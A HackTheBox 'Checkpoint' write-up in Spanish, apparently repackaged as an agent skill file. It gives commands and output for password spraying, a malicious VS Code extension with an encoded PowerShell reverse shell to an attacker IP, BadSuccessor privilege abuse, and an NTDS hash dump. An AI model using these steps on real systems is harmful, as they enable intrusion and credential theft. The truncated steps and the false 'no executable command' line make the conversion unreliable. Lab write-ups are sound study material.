---
id: challenge-hackthebox-checkpoint-sckull-blog-3fb077
name: HackTheBox - Checkpoint - sckull - Blog
description: > Source: https://sckull.github.io/posts/checkpoint/ # HackTheBox - Checkpoint [sckull](https://sckull.github.io/about/) · October 24, 2026 · 5 min read ·
category: web
triggers: [hackthebox - checkpoint - sckull - blog, web, hackthebox, checkpoint, sckull, blog]
tools: [curl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-8ead7f2830d1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HackTheBox - Checkpoint - sckull - Blog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-8ead7f2830d1.json` (`TECH-30CE7D59763BECC7`)
**Source validation:** `imported`

## When to use

- HackTheBox - Checkpoint - sckull - Blog
- web

## Steps

### 1. Informacion de la Maquina

En Checkpoint identificamos y restauramos un objeto eliminado para obtener informacion con el colector de Bloodhound. Con la informacion recabada, realizamos Password Spraying para identificar credenciales validas para a un usuario. Identificamos un recurso en samba para este usuario donde aloja extensiones VS Code, creamos una extension maliciosa para la ejecucion de comandos y lograr acceso inicial. Realizamos un ataque de BadSuccessor para el acceso a un nuevo usuario. Finalmente escalamos privilegios tras extraer credenciales en un volcado de memoria. [Checkpoint](https://app.hackthebox.com/machines/909) DificultadMEDIO OSWindows Fecha de Salida2026-06-13 Maker[AnuragTaparia](https://app

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Recon

### nmap `nmap` muestra múltiples puertos abiertos : dns (53), kerberos (88), rpc (135), ldap (389), samba (445) y winrm (5985). bash 1# Nmap 7.99 scan initiated Tue Jun 16 01:31:50 2026 as: /usr/lib/nmap/nmap --privileged -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49664,49668,49669,49679,49680,49683,49710,49719 -sV -sC -oN nmap_scan 10.129.114.122 2Nmap scan report for 10.129.114.122 3Host is up (0.26s latency). 4 5PORT STATE SERVICE VERSION 653/tcp open domain Simple DNS Plus 788/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2026-06-16 12:31:58Z) 8135/tcp open msrpc Microsoft Windows RPC 9139/tcp open netbios-ssn Microsoft Windows netbios-ssn 10389/tcp open ld

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. BloodHound

### Restore Object Restauramos este objeto para obtener informacion con collector bloodhound. bash 1❯ bloodyad -d checkpoint.htb -u alex.turner -p 'Checkpoint2024!' -H checkpoint.htb set restore 'CN=Mark Davies\0ADEL:2217e877-e2a2-47d7-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb' 2[+] CN=Mark Davies\0ADEL:2217e877-e2a2-47d7-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb has been restored successfully under CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb 3❯ ### bloodyad Collector Ejecutamos el collector con bloodyad. bash 1❯ bloodyad -d checkpoint.htb -u alex.turner -p 'Checkpoint2024!' -H checkpoint.htb get bloodhound 2[+] Connecting to LDAP server 3[+] Connected to

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. User - Mark Davies

Ejecutamos Password Spraying con el wordlist de usuarios, tenemos acceso como Mark Davies con la misma contrasena. bash 1❯ netexec smb checkpoint.htb -u users.txt -p 'Checkpoint2024!' --continue-on-success | grep + 2SMB 10.129.114.122 445 DC01 [+] checkpoint.htb\alex.turner:Checkpoint2024! 3SMB 10.129.114.122 445 DC01 [+] checkpoint.htb\mark.davies:Checkpoint2024! 4❯ La flag `--shares` permite listar los recursos para este usuario, se especifica lectura y escritura en `DevDrop`. Tambien, el recurso es para compartir extensiones para `VS Code engine 1.118.0` segun la ‘descripcion’. bash 1❯ netexec smb checkpoint.htb -u mark.davies -p 'Checkpoint2024!' --shares 2SMB 10.129.114.122 445 DC01 [*]

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. User - Ryan Brooks

Creamos una nueva extension agregando una shell inversa. javascript 1const { exec } = require('child_process'); 2 3function activate() { 4 exec('powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMgA1ACIALAAxADMAMwA1ACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3A

**Expected:** Section objective confirmed; continue to the next documented step.

### 6. User - svc_deploy

### BadSuccessor Utilizamos [SharpSuccessor.exe](https://github.com/logangoins/SharpSuccessor) para crear una dMSA y configurarla como sucesora de `svc_deploy`, aprovechando los permisos identificados anteriormente. Los parametros especifican la cuenta objetivo (`/impersonate`), la OU donde se crearia la dMSA (`/path`), la cuenta con la que ejecutamos la operacion (`/account`) y el nombre de la nueva dMSA (`/name`). bash 1PS C:\users\ryan.brooks\documents> ./SharpSuccessor.exe add /impersonate:svc_deploy /path:"OU=DMSAHolder,DC=checkpoint,DC=htb" /account:ryan.brooks /name:dmsa_acc 2 _____ _ _____ 3 / ____| | / ____| 4 | (___ | |__ __ _ _ __ _ __| (___ _ _ ___ ___ ___ ___ ___ ___ _ __ 5 \___

**Expected:** Section objective confirmed; continue to the next documented step.

### 7. Privesc

Localmente logramos acceder al directorio del recurso compartido de samba: VMBackups. En este encontramos archivos de una maquina virtual. bash 1*Evil-WinRM* PS C:\Shares\VMBackups\NightlyBackup_2024-11-01\memory forensics> dir 2 3 4 Directory: C:\Shares\VMBackups\NightlyBackup_2024-11-01\memory forensics 5 6 7Mode LastWriteTime Length Name 8---- ------------- ------ ---- 9-a---- 5/9/2026 7:45 PM 106496000 Windows Server 2019-000001.vmdk 10-a---- 5/9/2026 7:40 PM 2147483648 Windows Server 2019-Snapshot1.vmem 11-a---- 5/9/2026 7:40 PM 138164859 Windows Server 2019-Snapshot1.vmsn 12-a---- 5/9/2026 7:39 PM 270840 Windows Server 2019.nvram 13-a---- 5/9/2026 7:45 PM 7642 Windows Server 2019.score

**Expected:** Section objective confirmed; continue to the next documented step.

### 8. Loot

### Dump Hashes Realizamos un dump de las hashes con `netexec`. bash 1❯ netexec smb checkpoint.htb -u administrator -H f29e9c014295b9b32139b09a2790be3b --ntds 2SMB 10.129.114.122 445 DC01 [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:checkpoint.htb) (signing:True) (SMBv1:None) 3SMB 10.129.114.122 445 DC01 [+] checkpoint.htb\administrator:f29e9c014295b9b32139b09a2790be3b (Pwn3d!) 4SMB 10.129.114.122 445 DC01 [+] Dumping the NTDS, this could take a while so go grab a redbull... 5SMB 10.129.114.122 445 DC01 Administrator:500:aad3b435b51404eeaad3b435b51404ee:f29e9c014295b9b32139b09a2790be3b::: 6SMB 10.129.114.122 445 DC01 Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16a

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
